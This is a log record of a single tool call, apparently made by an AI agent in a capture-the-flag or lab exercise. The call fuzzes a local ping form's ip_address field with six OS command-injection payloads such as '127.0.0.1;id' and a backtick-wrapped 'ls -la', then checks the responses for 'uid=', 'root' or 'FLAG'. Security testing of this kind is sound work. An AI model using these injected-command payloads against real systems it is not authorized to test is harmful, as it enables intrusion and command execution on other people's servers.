# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"ip_address":"{{params(payload)}}"},"fuzztag":true,"max-requests":6,"method":"POST","regexp-match":"(uid=|FLAG|root|output)","timeout":20,"url":"http://127.0.0.1:32869/ping","variables":{"payload":["127.0.0.1;ls -la","127.0.0.1 \u0026\u0026 ls -la","127.0.0.1 | ls -la","127.0.0.1\nls -la","127.0.0.1;id","127.0.0.1`ls -la`"]}},"identifier":"cmdi_probe_batch"}
```

